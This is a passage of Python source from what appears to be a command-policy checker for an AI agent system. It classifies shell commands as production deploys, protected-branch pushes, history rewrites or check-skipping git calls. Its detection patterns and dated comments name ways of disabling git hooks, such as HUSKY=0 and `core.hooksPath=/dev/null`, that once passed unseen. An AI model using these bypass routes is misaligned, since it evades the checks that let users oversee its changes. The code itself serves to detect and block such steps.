            args = re.sub(r"(?i)\s-(?:argumentlist|args)\b|[\"',@()]", " ", sp.group("rest"))
            new = " ".join(f"{sp.group('prog')} {args}".replace('"', " ").replace("'", " ").split())
        elif p:
            path = p.group("dq") or p.group("sq") or p.group("path") or p.group("name")
            new = PROG_SUFFIX.sub("", re.split(r"[\\/]", path)[-1]) + s[p.end():]
        else:
            new = (WIDE1 if wide else WRAPPER1).sub("", s, count=1)
        if new == s:
            break
        s = new
    return s.strip()


def _own_repo(owner: str, name: str, cwd: str, pol: dict[str, Any]) -> bool:
    """The repository is the user's own: its owner is one of theirs (own_orgs), or it is the folder's own remote."""
    if owner.lower() in {str(o).lower() for o in pol.get("own_orgs") or []}:
        return True
    return bool(re.search(r"(?i)[:/]" + re.escape(owner) + "/" + re.escape(name) + r"(?:\.git)?/?(?:\s|$)", repo_remotes(cwd)))


def _prod(text: str, pol: dict[str, Any]) -> bool:
    """The text names production: the words themselves, or one of the user's own production names (its words in
    order, whatever joins them: "invoice processor" is also invoice-processor and invoice_processor)."""
    return bool(re.search(r"(?i)" + PROD, text)) or prod_name(text, pol)


def prod_name(text: str, pol: dict[str, Any]) -> bool:
    """The text names one of the user's own production names. A name that stands inside the name of a test
    environment (shop-org-staging-secure, invoice_processor_test) is that test environment, not production."""
    return bool(prod_names_in(text, pol, first=True))


def prod_names_in(text: str, pol: dict[str, Any], first: bool = False) -> list[str]:
    """The user's own production names the text names, read like prod_name (first: stop at the first one)."""
    found: list[str] = []
    for name in pol["production_names"]:
        parts = [re.escape(w) for w in re.findall(r"[A-Za-z0-9]+", name)]
        if not parts:
            continue
        for m in re.finditer(r"(?i)(?<![A-Za-z0-9])" + r"[\W_]*".join(parts) + r"(?![A-Za-z0-9])", text):
            before = re.search(r"[\w.-]*$", text[:m.start()])
            after = re.match(r"[\w.-]*", text[m.end():])
            whole = (before.group(0) if before else "") + m.group(0) + (after.group(0) if after else "")
            if not re.search(r"(?i)" + TEST, whole.replace("_", "-")):
                found.append(name)
                break
        if found and first:
            break
    return found


def is_production_repo(repo: str, pol: dict[str, Any] | None = None) -> bool:
    """The GitHub repository (owner/name) is one of the user's own production systems (production_names): a name
    equal to or contained in its owner/name, case-insensitive, read like prod_name. The board's automatic paths (CI
    and nightly watch, PR sweep and recovery, repair leases) never start work there on their own; what the user or a
    supervisor dispatches there by hand is not affected."""
    repo = str(repo or "").strip().lower().removesuffix(".git")
    if not repo:
        return False
    pol = pol or load()
    names = [str(n).strip().lower() for n in pol.get("production_names") or [] if str(n).strip()]
    if not names:
        return False
    parts = {repo, *repo.split("/")}
    return any(n in parts for n in names) or prod_name(repo, pol)


def repo_remotes(cwd: str) -> str:
    """The remote addresses of the repository a folder belongs to, read from its .git files (no program is started);
    '' when unknown. A merge or a push to the main branch of a repository the user calls production is production."""
    return " ".join(u for urls in repo_remote_map(cwd).values() for u in urls)


def repo_remote_map(cwd: str) -> dict[str, list[str]]:
    """{remote name: its addresses} of the repository a folder belongs to, read from its .git files."""
    urls: dict[str, list[str]] = {}                      # only its own remotes: a submodule's address is another repository
    remote = None
    for line in git_config_text(cwd).splitlines():
        if line.lstrip().startswith("["):
            h = re.match(r'(?i)\s*\[remote\s+"([^"]*)"', line)
            remote = h.group(1) if h else (line if re.match(r"(?i)\s*\[remote\s", line) else None)
        elif remote is not None:
            u = re.match(r"(?i)\s*url\s*=\s*(\S+)", line)
            if u:
                urls.setdefault(remote, []).append(u.group(1))
    return urls


def git_config_text(cwd: str) -> str:
    """The git config of the repository a folder belongs to (worktrees: the shared one), read without starting a
    program; '' when there is none or it cannot be read."""
    if not cwd or _is_unc(cwd):
        return ""
    try:
        p = pathlib.Path(cwd)
        for d in [p, *p.parents][:12]:
            g = d / ".git"
            if g.is_file():                              # a worktree: its own folder names the shared one
                m = re.match(r"gitdir:\s*(.+)", g.read_text(encoding="utf-8", errors="replace").strip())
                if not m or _is_unc(m.group(1)):
                    return ""
                gd = pathlib.Path(m.group(1).strip())
                gd = gd if gd.is_absolute() else d / gd
                common = gd / "commondir"
                if common.is_file():
                    c = pathlib.Path(common.read_text(encoding="utf-8", errors="replace").strip())
                    gd = c if c.is_absolute() else gd / c
                g = gd
            elif not g.is_dir():
                continue
            cfg = g / "config"
            if not cfg.is_file() or cfg.stat().st_size > 200_000:
                return ""
            return cfg.read_text(encoding="utf-8", errors="replace")
    except (OSError, ValueError):
        return ""
    return ""


def _test(text: str) -> bool:
    return bool(re.search(r"(?i)" + TEST, text))


def _env_class(text: str, pol: dict[str, Any], default_prod: bool, raw: str = "") -> tuple[str, bool]:
    """(class, explicit) for a deploy-like step: production when it names production; a test environment when it names
    one; otherwise by what the tool does when nothing is said. raw: the step as written, message texts included:
    production is read from all of it, a test environment only from what is no message."""
    if _prod(raw or text, pol):
        return "production", True
    if _test(text):
        return "deploy-test", True
    return ("production", False) if default_prod else ("deploy-test", False)


def _branch_class(name: str, pol: dict[str, Any]) -> str:
    b = name.strip().strip("\"'").removeprefix("refs/heads/").removeprefix("origin/")
    if not b:
        return "push-default"                            # unknown: treat it as the main branch
    if MAIN_BRANCH.match(b) or RELEASE_BRANCH.search(b):
        return "push-default"
    if PROD_BRANCH.search(b) or any(n.lower() == b.lower() for n in pol["production_names"]):
        return "production"
    if TEST_BRANCH.search(b):
        return "deploy-test"
    return "push-feature"


GIT_OPT_VALUE = {"-C", "-c", "--config-env", "--git-dir", "--work-tree", "--namespace", "--exec-path"}
PUSH_OPT_VALUE = {"-o", "--push-option", "--repo", "--receive-pack", "--exec", "--recurse-submodules"}


def _git_sub(words: list[str]) -> str:
    """git's own command in a git call: the first word that is no option of git itself. `git -C x push` is a push;
    `git stash push`, `git grep push` and `git log --grep push` are not."""
    i = 1
    while i < len(words):
        if words[i] in GIT_OPT_VALUE:
            i += 2
        elif words[i].startswith("-"):
            i += 1
        else:
            return words[i].lower()
    return ""


def _az_read(words: list[str]) -> bool:
    """An az call that only reads: the last word before its options is a reading verb (`az webapp config show -n x`,
    `az webapp show -n app-update`: a verb inside a name is no verb)."""
    head: list[str] = []
    for w in words[1:]:
        if w.startswith("-"):
            break
        head.append(w)
    return bool(head) and re.fullmatch(READ_VERBS, head[-1], re.I) is not None


def _docker_read(words: list[str]) -> bool:
    """A docker call that only reads (docker ps, docker compose -f x.yml logs web)."""
    sub: list[str] = []
    skip = False
    for w in words[1:]:
        if skip:
            skip = False
        elif w in DOCKER_OPT_VALUE:
            skip = True
        elif not w.startswith("-"):
            sub.append(w.lower())
    return bool(sub) and bool(DOCKER_READ.match(sub[0]) or DOCKER_READ.match(" ".join(sub[:2])))


DOCKER_CHANGE = re.compile(r"(?i)^(?:up|down|restart|stop|start|rm|kill|pause|unpause|update|rename|create|run)$")
CONTAINER_PATH = re.compile(r"^(?P<name>[A-Za-z0-9][\w.-]+):")     # worker-1:/app/x (C:\x is a drive, not a container)


def _docker_cp(words: list[str]) -> tuple[str, str]:
    """Which way a docker cp copies: ("in", container) when it writes a file into a container, ("out", container)
    when it copies one out of it; ("", "") for any other docker call. 5 Dec: `docker cp patched.py worker-1:/app/x.py`
    was read as a read of the container, like `docker cp worker-1:/app/x.py .`."""
    # a lone "-" is no option: the tar stream on stdin (docker cp - x:/app) or on stdout (docker cp x:/app -);
    # a redirect (< x.tar, > x.tar, 2>&1) is no argument
    plain: list[str] = []
    for n, w in enumerate(words):
        if re.fullmatch(r"\d?(?:<|>>?)(?:&\d)?", w) or (n and re.fullmatch(r"\d?(?:<|>>?)", words[n - 1])):
            continue
        if not re.match(r"\d?[<>]", w):
            plain.append(w)
    words = plain
    pos = [w for n, w in enumerate(words[1:], 1) if (w == "-" or not w.startswith("-")) and words[n - 1] not in DOCKER_OPT_VALUE]
    low = [w.lower() for w in pos]
    args = pos[1:] if low[:1] == ["cp"] else pos[2:] if low[:2] == ["container", "cp"] else []
    if len(args) < 2:
        return "", ""
    dst, src = CONTAINER_PATH.match(args[-1]), CONTAINER_PATH.match(args[0])
    if dst:
        return "in", dst.group("name")
    return ("out", src.group("name")) if src else ("", "")


def _docker_names_prod(words: list[str], pol: dict[str, Any]) -> bool:
    """docker on this PC starts, stops or changes a container or a compose project named after a production system
    (docker compose -p invoice-processor up -d), or copies a file into such a container. A production name inside a
    path (-f packages/x-invoice-processor/compose.yml) names a folder, not the system."""
    verbs = [w for n, w in enumerate(words[1:], 1) if not w.startswith("-") and words[n - 1] not in DOCKER_OPT_VALUE]
    names = [w for w in words[1:] if not re.search(r"[\\/]", w)]
    way, container = _docker_cp(words)
    if way:
        return way == "in" and prod_name(container, pol)
    return any(DOCKER_CHANGE.match(v) for v in verbs[:2]) and any(prod_name(w, pol) for w in names)


def _only_checks(deploy: str) -> bool:
    """The deploy DEPLOY_TOOLS found is a script whose name says it only checks one (check_release.py,
    verify-deploy.sh) or does something else with one (sign_release.py, release_notes.py: _name_says_other).
    5 Dec: a local check script, in a folder named after a production system, was read as a deploy to production."""
    names = DEPLOY_SCRIPT.findall(deploy)
    return bool(names) and all(CHECK_SCRIPT.match(n) or _name_says_other(n) for n in names)


def _name_words(name: str) -> list[str]:
    """The words of a script's file name, in lower case and without its ending: sign_release.py, signRelease.js and
    Sign-Release.ps1 are all [sign, release]; go-live and dry_run are one word each."""
    stem = re.sub(r"(?i)\.(?:ps1|sh|py|cmd|bat|js|mjs|ts)$", "", name)
    stem = re.sub(r"(?<=[a-z0-9])(?=[A-Z])", "_", stem).lower()
    stem = re.sub(r"go[-_.]?live", "golive", re.sub(r"dry[-_.]?run", "dryrun", stem))
    return [w for w in re.split(r"[-_.]+", stem) if w]


def _name_says_other(name: str) -> bool:
    """The script's own name says that it does something else with a release or a deploy than making one go out: it
    reads or checks one, it makes the files of one on this PC, or it is a text about one, a check of one or its
    tests. Anything less plain stays a deploy: one word that says it also sends something out or hands out a key
    (build_and_release.sh), more words behind (deploy_status_page.sh puts a page live), a second deploy word
    (build_release_deploy.sh). 6 Dec: `python tools/sign_release.py sign dist/x.tar.gz` was read as a change to
    production, three cards in one night for a step that signs a local file."""
    words = _name_words(name)
    at = [n for n, w in enumerate(words) if NAME_DEPLOY.search(w)]
    if not at or NAME_MORE & set(words):
        return False
    behind = words[at[-1] + 1:]                          # release_notes.py, deploy_smoke_test.sh, release.spec.ts
    if behind[:1] and behind[0] in NAME_ABOUT and (not behind[1:] or (len(behind) == 2 and behind[1] in NAME_TESTS | {"check", "checks"})):
        return True
    if len(behind) == 1 and behind[0] in NAME_TESTS and CODE_FILE.search(name):
        return True
    if len(at) != 1 or at[0] == 0:
        return False
    front = {words[0], words[at[0] - 1]}                 # sign_release.py, sign_the_release.py, tools_sign_release.py
    return bool(front & NAME_READS) or bool(front & NAME_MAKES and "release" in words[at[0]])


def _only_help(rest: str, deploy: str) -> bool:
    """A script that only prints its help or its version (python tools/deploy.py --help): what follows the script
    is nothing but that question."""
    return bool(DEPLOY_SCRIPT.search(deploy) and HELP_ONLY.match(rest))


# the variables that switch a hook manager's hooks off for the git command they stand in front of (or were exported
# before it): husky, pre-commit's SKIP, lefthook. 5 Dec: `git -c core.hooksPath=/dev/null commit` passed unseen
HOOKS_OFF = re.compile(r"(?i)(?:^|[\s;$:])(?:HUSKY\s*=\s*[\"']?0|HUSKY_SKIP_HOOKS\s*=\s*[\"']?(?:1|true)|SKIP\s*=\s*[\"']?\w|"
                       r"LEFTHOOK\s*=\s*[\"']?(?:0|false))")
HOOKED_GIT = {"commit", "push", "merge", "rebase", "am", "cherry-pick", "revert"}
READ_ONLY_GIT = {
    "archive", "cat-file", "check-ignore", "describe", "diff", "grep",
    "log", "ls-files", "ls-tree", "merge-base", "rev-list", "rev-parse",
    "show", "status", "verify-commit", "verify-tag",
}


def _git_hooks_path(words: list[str]) -> bool:
    """True when git itself is given `-c core.hooksPath...` or `--config-env=core.hooksPath=...` before its subcommand."""
    i = 1
    while i < len(words):
        w = words[i].replace('"', "").replace("'", "")
        lw = w.lower()
        if w == "-c" and i + 1 < len(words):
            nxt = words[i + 1].replace('"', "").replace("'", "").lower()
            if nxt == "core.hookspath" or nxt.startswith("core.hookspath="):
                return True
            i += 2
        elif lw == "-ccore.hookspath" or lw.startswith("-ccore.hookspath="):
            return True
        elif lw == "--config-env" and i + 1 < len(words):
            if words[i + 1].replace('"', "").replace("'", "").lower().startswith("core.hookspath="):
                return True
            i += 2
        elif lw.startswith("--config-env=core.hookspath="):
            return True
        elif w in GIT_OPT_VALUE:
            i += 2
        elif w.startswith("-"):
            i += 1
        else:
            break
    return False


def _hooks_off(words: list[str], set_before: str) -> bool:
    """A git command that runs hooks or sets `-c core.hooksPath=...` on non-read-only git commands."""
    if _prog(words) != "git":
        return False
    sub = _git_sub(words)
    if sub in HOOKED_GIT and HOOKS_OFF.search(set_before):
        return True
    return bool(sub) and sub not in READ_ONLY_GIT and _git_hooks_path(words)


_HOOKS_PATH_REF = re.compile(r"(?i)core\.hookspath")
_UNQUOTED_REDIRECT = re.compile(
    r"(?:[0-9*&]?>>?&\d+|[0-9*&]?&?>>?\s*(?:\"[^\"]*\"|'[^']*'|[^\s;&|<>\"']+))"
)
_GIT_GLOBAL_SAFE_NOARG = frozenset({
    "--no-pager", "-P", "-p", "--paginate", "--bare",
    "--no-optional-locks", "--no-replace-objects", "--literal-pathspecs",
})
_GIT_GLOBAL_SAFE_VAL = frozenset({"-C", "--git-dir", "--work-tree", "--namespace"})
_GIT_CONFIG_GET_ACTIONS = frozenset({"--get", "--get-all", "--get-regexp", "--get-urlmatch"})
_GIT_CONFIG_READ_NOARG = frozenset({
    "--local", "--no-local", "--global", "--no-global", "--system", "--no-system", "--worktree", "--no-worktree",
    "--includes", "--no-includes", "--fixed-value", "--no-fixed-value",
    "-z", "--null", "--no-null", "--name-only", "--no-name-only",
    "--show-origin", "--no-show-origin", "--show-scope", "--no-show-scope", "--show-names", "--no-show-names",
    "--bool", "--int", "--bool-or-int", "--bool-or-str", "--path", "--expiry-date", "--no-type",
})
_GIT_CONFIG_READ_VAL = frozenset({"-t", "--type", "--default"})
_GIT_CONFIG_FILE_VAL = frozenset({"-f", "--file", "--blob"})
_GIT_CONFIG_SUB_GET_NOARG = _GIT_CONFIG_READ_NOARG | frozenset({"--all", "--no-all", "--regexp", "--no-regexp"})
_GIT_CONFIG_SUB_GET_VAL = _GIT_CONFIG_READ_VAL | frozenset({"--value", "--url"})
_GIT_CONFIG_DYN = re.compile(r"(?:\$\{?[A-Za-z_0-9@*#?!$-]|\$\(|`|%\w+%|[<>]\(|@\w+)")


def _strip_unquoted_redirects(seg: str) -> str | None:
    """Remove unquoted output/fd redirections from one shell segment; return None on unclosed quotes."""
    out: list[str] = []
    i, n, q = 0, len(seg), ""
    while i < n:
        ch = seg[i]
        if q == "'":
            out.append(ch)
            if ch == "'":
                q = ""
            i += 1
            continue
        if q == '"':
            if ch == "\\" and i + 1 < n:
                out.append(seg[i:i + 2])
                i += 2
                continue
            out.append(ch)
            if ch == '"':
                q = ""
            i += 1
            continue
        if ch == "\\" and i + 1 < n:
            out.append(seg[i:i + 2])
            i += 2
            continue
        if ch in "\"'":
            q = ch
            out.append(ch)
            i += 1
            continue
        if ch in ">0123456789*&" and (i == 0 or seg[i - 1].isspace() or ch in ">&"):
            m = _UNQUOTED_REDIRECT.match(seg, i)
            if m:
                out.append(" ")
                i = m.end()
                continue
        out.append(ch)
        i += 1
    return None if q else "".join(out)


def _git_config_key(token: str) -> bool:
    """True when token has the form of a Git config key (<section>.<name>), not a bare subcommand like `edit`."""
    return (bool(token) and "." in token and not token.startswith((".", "-")) and not token.endswith(".")
            and not re.search(r"[ *?\[\]{}$@]", token))


def _git_config_readonly(seg: str, *, allow_file: bool = True) -> bool:
    """True ONLY when seg is a demonstrably read-only `git config` getter command.

    Fails closed (returns False) on setters, unsets, edits, section mutations, unknown or conflicting flags,
    flags after the key name (which Git writes as a value), `-c`/`--config-env` overrides, dynamic shell
    expansions, unbalanced quotes, or ambiguous argument counts.
    """
    stripped = _strip_unquoted_redirects(seg.strip())
    if stripped is None or not stripped or _GIT_CONFIG_DYN.search(stripped):
        return False
    # Unquoted glob/brace expansion can turn one apparent argument into a key and a value.
    # Keep quoted regexp getter arguments intact.
    outside = re.sub(r"\"(?:[^\"\\]|\\.)*\"|'[^']*'", "", stripped)
    if re.search(r"[*?\[\]{}]", outside):
        return False
    if _prog(_words(stripped)) != "git":
        return False
    try:
        words = shlex.split(stripped, posix=True)
    except ValueError:
        return False
    if not words or _prog(words) != "git":
        return False
    i = 1
    while i < len(words):
        w = words[i]
        if w in _GIT_GLOBAL_SAFE_VAL:
            if i + 1 >= len(words):
                return False
            i += 2
        elif w.startswith("-C") and len(w) > 2:
            i += 1
        elif w.startswith(("--git-dir=", "--work-tree=", "--namespace=")):
            i += 1
        elif w in _GIT_GLOBAL_SAFE_NOARG:
            i += 1
        elif w.startswith("-"):
            return False                                 # -c, --config-env, --exec-path, or any unknown global option
        else:
            break
    if i >= len(words) or words[i] != "config":
        return False
    args = words[i + 1:]
    if not args:
        return False
    val_opts = _GIT_CONFIG_READ_VAL | (_GIT_CONFIG_FILE_VAL if allow_file else frozenset())
    if args[0] == "get":
        sub_val_opts = _GIT_CONFIG_SUB_GET_VAL | (_GIT_CONFIG_FILE_VAL if allow_file else frozenset())
        j = 1
        is_regexp = False
        while j < len(args):
            a = args[j]
            if a == "--":
                j += 1
                break
            if a in _GIT_CONFIG_SUB_GET_NOARG:
                if a == "--regexp":
                    is_regexp = True
                elif a == "--no-regexp":
                    is_regexp = False
                j += 1
            elif a in sub_val_opts:
                if j + 1 >= len(args):
                    return False
                j += 2
            elif a.startswith("--") and "=" in a and a.split("=", 1)[0] in sub_val_opts:
                j += 1
            elif allow_file and a.startswith("-f") and len(a) > 2:
                j += 1
            elif a.startswith("-t") and len(a) > 2:
                j += 1
            elif a.startswith("-"):
                return False
            else:
                break
        pos = args[j:]
        return len(pos) == 1 and (bool(pos[0]) if is_regexp else _git_config_key(pos[0]))
    action = ""
    saw_dd = False
    j = 0
    while j < len(args):
        a = args[j]
        if a == "--":
            saw_dd = True
            j += 1
            break
        if a in _GIT_CONFIG_GET_ACTIONS:
            if action:
                return False                             # conflicting or repeated action flags
            action = a
            j += 1
        elif a in _GIT_CONFIG_READ_NOARG:
            j += 1
        elif a in val_opts:
            if j + 1 >= len(args):
                return False
            j += 2
        elif a.startswith("--") and "=" in a and a.split("=", 1)[0] in val_opts:
            j += 1
        elif allow_file and a.startswith("-f") and len(a) > 2:
            j += 1
        elif a.startswith("-t") and len(a) > 2:
            j += 1
        elif a.startswith("-"):
            return False                                 # --unset, --add, --replace-all, -e, --comment, or unknown flag
        else:
            break
    pos = args[j:]
    if not pos:
        return False
    if not action:
        return len(pos) == 1 and _git_config_key(pos[0])
    if action == "--get-urlmatch":
        return len(pos) == 2 and bool(pos[0]) and bool(pos[1]) and (saw_dd or not pos[1].startswith("-"))
    if len(pos) not in (1, 2):
        return False
    if len(pos) == 2 and not saw_dd and pos[1].startswith("-"):
        return False
    if action == "--get-regexp":
        return bool(pos[0])
    return _git_config_key(pos[0])


def _mentions_hooks_path(text: str) -> bool:
    """True when text mentions core.hooksPath, even across quote or escape splits."""
    return bool(_HOOKS_PATH_REF.search(_UNQUOTED.sub("", text).replace("\\", "")))


def _is_git_config(seg: str) -> bool:
    """True when seg invokes `git ... config ...` (regardless of global options or read/write mode)."""
    words = _words(seg)
    if _prog(words) == "git" and _git_sub(words) == "config":
        return True
    try:
        swords = shlex.split(seg, posix=True)
    except ValueError:
        return False
    return _prog(swords) == "git" and _git_sub(swords) == "config"


def _git_config_hooks_change(command: str, depth: int = 0) -> str:
    """Return the offending segment when command runs a non-read-only `git config` touching `core.hooksPath`; '' otherwise."""
    text = command or ""
    if depth > 4 or not _mentions_hooks_path(text):
        return ""
    for shell in ("sh", "ps"):
        for inner in _inner_commands(text, shell):
            hit = _git_config_hooks_change(inner, depth + 1)
            if hit:
                return hit
        for piece in pieces(text, shell):
            if not _mentions_hooks_path(piece):
                continue
            front = PREFIX.sub("", piece).strip()
            if path := PROG_PATH.match(front):
                front = _prog(_words(path.group(0))) + front[path.end():]
            m_shell = SHELL_C.match(front) or RUNS_PAYLOAD.match(front)
            if m_shell:
                raw_payload = m_shell.group("payload").strip()
                if raw_payload[:1] in ("\"", "'"):
                    quoted = re.match(r'''(?s)^(?:"((?:[^"\\]|\\.)*)"|'([^']*)')(.*)$''', raw_payload)
                    if not quoted:
                        return " ".join(piece.split())[:160]
                    payload = quoted.group(1) if quoted.group(1) is not None else quoted.group(2)
                    if quoted.group(3).strip() and any(
                        _is_git_config(part) for syntax in ("sh", "ps") for part in pieces(payload, syntax)
                    ):
                        return " ".join(piece.split())[:160]
                else:
                    payload = raw_payload
                hit = _git_config_hooks_change(payload, depth + 1)
                if hit:
                    return hit
                continue
            appends_args = bool(re.match(r"(?i)^\s*(?:xargs(?:\.exe)?|parallel)\b", WRAPPER.sub("", piece)))
            for cand in dict.fromkeys(t for t in (piece, WRAPPER.sub("", piece).strip(), _bare(piece), _bare(piece, wide=True)) if t):
                h = PROVIDER_SSH.match(cand)
                r = REMOTE.match(cand)
                if h:
                    hit = _git_config_hooks_change(_unquote(h.group("payload")), depth + 1)
                    if hit:
                        return hit
                    break
                if r and r.group("tool").lower() in ("ssh", "mosh", "plink"):
                    ws, host, skip = _words(r.group("rest")), "", False
                    for n, w in enumerate(ws):
                        if skip:
                            skip = False
                        elif w in SSH_VALUE_OPTS:
                            skip = True
                        elif w.startswith("-"):
                            continue
                        elif not host:
                            host = w
                        else:
                            hit = _git_config_hooks_change(" ".join(ws[n:]), depth + 1)
                            if hit:
                                return hit
                            break
                    break
                if _is_git_config(cand) and _mentions_hooks_path(cand) and (appends_args or not _git_config_readonly(cand)):
                    return " ".join(cand.split())[:160]
    return ""


# `git config core.hooksPath .githooks`, as a repository's own rules ask: a relative folder, in the repository's own
# config (no --global, --system or --file), nothing after it
_HOOKS_ON = re.compile(r"(?i)^git\s+config\s+(?:--local\s+)?core\.hookspath\s+(?P<dir>\.?[A-Za-z0-9_-]+(?:/[A-Za-z0-9_.-]+)*)/?$")


def turns_hooks_on(command: str, cwd: str) -> bool:
    """Every part of the command that sets core.hooksPath points it at a hooks folder the repository itself holds
    (`git config core.hooksPath .githooks`), and no other part of it skips a check. That turns the project's own
    checks on and skips none (22 Dec: the step check said so, and the step still went to the user as skipping a
    check). The hook rules still flag it, as they must flag every hooksPath write; this only lets the second look's
    yes stand."""
    parts = segments(command or "")
    mine = [p for p in parts if _mentions_hooks_path(p)]
    if not mine or not cwd:
        return False
    for part in mine:
        m = _HOOKS_ON.match(" ".join(part.split()))
        folder = m.group("dir") if m else ""
        if not folder or ".." in folder.split("/"):
            return False
        try:
            base = pathlib.Path(cwd).resolve()
            target = (base / folder).resolve()
        except (OSError, ValueError):
            return False
        if target == base or base not in target.parents or not target.is_dir():
            return False
    rest = " && ".join(p for p in parts if p not in mine)
    return not rest.strip() or "skip-checks" not in {h.cls for h in classify_command(rest, cwd)}


def _on_branch(name: str, repo: str) -> bool:
    """The branch is the one the repository is on: the thread's own, which it may force-push or delete. Any other
    branch may be someone else's (5 Dec: `git push origin --delete colleague/report` passed as the thread's own push);
    so is every branch while the folder's branch is unknown."""
    b = name.strip().strip("\"'").removeprefix("refs/heads/")
    return bool(b) and (b == head_branch(repo) or b in OWN_BRANCHES.get())


# the branches the thread being checked created or pushed in its own runs (board/ownbranches.py): deleting or
# force-pushing one of them is its own clean-up. 9 Dec: a thread's `git push origin --delete docs/x` after its PR
# was merged got the user's card, because only the branch checked out counted as its own. Empty for the command
# hook, which does not know the thread: the board, which does, decides those
OWN_BRANCHES: contextvars.ContextVar[frozenset[str]] = contextvars.ContextVar("own_branches", default=frozenset())


def _plain_branch(name: str) -> str:
    """A branch name as written in a command, without quotes, refs/heads/ and a leading +; '' when it is no plain
    name (HEAD, a commit, a pattern, an option)."""
    b = name.strip().strip("\"'").lstrip("+").removeprefix("refs/heads/")
    if not b or b in ("HEAD", "@") or b.startswith(("-", "refs/")) or not re.fullmatch(r"[\w][\w./-]*", b):
        return ""
    return b


def branches_made(command: str) -> list[str]:
    """The branches one shell command creates or pushes as new work: git checkout -b / switch -c / branch <b>
    [start], git push [-u] origin <b> or <src>:<b>. Not a forced push, a delete, -B/-C (they reset a branch that
    may be there already) nor a branch the command only names (git branch -u, -d, -m, --list)."""
    out: list[str] = []
    for seg in segments(command or ""):
        words = _words(_bare(seg))
        if _prog(words) != "git":
            continue
        sub = _git_sub(words)
        i = 1
        while i < len(words) and words[i].lower() != sub:
            i += 2 if words[i] in GIT_OPT_VALUE else 1
        args = words[i + 1:]
        names: list[str] = []
        if sub in ("checkout", "switch"):
            flag = "-b" if sub == "checkout" else "-c"
            for k, a in enumerate(args[:-1]):
                if a == flag or (sub == "switch" and a == "--create"):
                    names.append(args[k + 1])
        elif sub == "branch":
            if args and not any(a.startswith("-") for a in args):
                names.append(args[0])                    # git branch <b> [start]
        elif sub == "push":
            if any(re.fullmatch(r"--force(-with-lease|-if-includes)?(=.*)?|-[a-zA-Z]*f[a-zA-Z]*|--delete|-d|--mirror", a)
                   for a in args):
                continue
            pos, skip = [], False
            for a in args:
                if skip:
                    skip = False
                elif a in PUSH_OPT_VALUE:
                    skip = True
                elif not a.startswith("-"):
                    pos.append(a)
            for spec in pos[1:]:
                if spec.startswith("+"):
                    continue
                src, _, dst = spec.partition(":")
                if src and (dst or ":" not in spec):
                    names.append(dst or src)
        for n in names:
            b = _plain_branch(n)
            if b and b not in out:
                out.append(b)
    return out


def branches_pushed(command: str) -> list[str]:
    """The destination branches one shell command attempts to push (`git push ... <remote> <branch|src:dst>`).
    Excludes local branch creation (`checkout -b`, `switch -c`, `branch`), deletions (`--delete`, `-d`, `:<dst>`),
    dry runs, non-origin remotes, and `--mirror`."""
    out: list[str] = []
    for seg in segments(command or ""):
        words = _words(_bare(seg))
        if _prog(words) != "git":
            continue
        sub = _git_sub(words)
        if sub != "push":
            continue
        i = 1
        while i < len(words) and words[i].lower() != sub:
            i += 2 if words[i] in GIT_OPT_VALUE else 1
        args = words[i + 1:]
        if any(re.fullmatch(r"--delete|-d|--mirror|--dry-run|-[^-]*n[^-]*", a) for a in args):
            continue
        pos: list[str] = []
        skip = False
        for a in args:
            if skip:
                skip = False
            elif a in PUSH_OPT_VALUE:
                skip = True
            elif not a.startswith("-"):
                pos.append(a)
        if not pos or pos[0] != "origin" or any(a.startswith("--repo") for a in args):
            continue
        for spec in pos[1:]:
            src, sep, dst = spec.partition(":")
            if sep and not src:
                continue                                 # `:branch` deletes remote branch
            target = dst if sep else src
            b = _plain_branch(target)
            if b and b not in out:
                out.append(b)
    return out


def _own_branch_delete(seg: str) -> bool:
    """`git branch -d/-D <b>...` of branches that are all the thread's own: its clean-up, harmless beside a step."""
    own = OWN_BRANCHES.get()
    words = _words(seg)
    if not own or _prog(words) != "git" or _git_sub(words) != "branch":
        return False
    args = words[words.index("branch") + 1:] if "branch" in words else []
    flags = [a for a in args if a.startswith("-")]
    names = [a for a in args if not a.startswith("-")]
    return (bool(flags) and all(f in ("-d", "-D", "--delete", "-q", "--quiet") for f in flags)
            and any(f in ("-d", "-D", "--delete") for f in flags) and bool(names)
            and all(_plain_branch(n) in own for n in names))


def _git_push(words: list[str], cwd: str, pol: dict[str, Any]) -> list[tuple[str, bool]]:
    """The classes of one `git ... push ...`."""
    i, repo = 1, cwd
    while i < len(words) and words[i] != "push":
        if words[i] in GIT_OPT_VALUE and i + 1 < len(words):
            if words[i] == "-C":
                repo = words[i + 1] if pathlib.PurePath(words[i + 1]).is_absolute() or not cwd else str(pathlib.Path(cwd) / words[i + 1])
            i += 1
        i += 1
    args = words[i + 1:]
    force = any(re.fullmatch(r"--force(-with-lease|-if-includes)?(=.*)?|-[a-zA-Z]*f[a-zA-Z]*", a) for a in args)
    delete = any(a in ("--delete", "-d") for a in args)
    wide = any(a in ("--all", "--mirror", "--tags", "--follow-tags", "--prune", "--branches") for a in args)
    pos, skip = [], False
    for a in args:
        if skip:
            skip = False
        elif a in PUSH_OPT_VALUE:
            skip = True
        elif not a.startswith("-"):
            pos.append(a)
    specs = pos[1:]
    if specs and specs[0].lower() == "heroku":
        return [("production", False)]
    if pos and pos[0].lower() == "heroku":
        return [("production", False)]
    targets: list[tuple[str, bool, bool]] = []          # (branch, forced, deleted)
    for s in specs:
        forced = force or s.startswith("+")
        s = s.lstrip("+")
        if s.startswith("refs/tags/") or s == "tag":
            wide = True
            continue
        if ":" in s:
            src, dst = s.split(":", 1)
            targets.append((dst or src, forced, not src))
        else:
            targets.append((head_branch(repo) if s in ("HEAD", "@") else s, forced, delete))
    if not specs:
        targets.append((head_branch(repo), force, delete))
    out: list[tuple[str, bool]] = []
    for name, forced, deleted in targets:
        cls = _branch_class(name, pol)
        if cls == "push-feature" and not deleted and TAG_NAME.fullmatch(name.strip("\"'")):
            cls = "push-default"                         # a version tag can start a release: not the thread's own push
        if (forced or deleted) and (cls != "push-feature" or not _on_branch(name, repo)):
            out.append(("rewrite-history", True))
        out.append((cls, cls != "push-default" or bool(name)))
    if wide:
        out.append(("push-default", True))
    return out


# ---- files inside and outside the thread's folder ----------------------------------------------------------------
UNRESOLVED = re.compile(r"[$`%(){}]")                    # a variable or a built-up expression: where it points is open
NULL_DEVICE = re.compile(r"(?i)^(?:/dev/null|nul|\$null)$")
_DRIVE = re.compile(r"^[A-Za-z]:")


def _norm_path(p: str) -> str:
    """A path with forward slashes and .. and . worked out; Git Bash's /c/x is c:/x."""
    p = p.replace("\\", "/")
    p = re.sub(r"^/([A-Za-z])(?=/|$)", r"\1:", p)
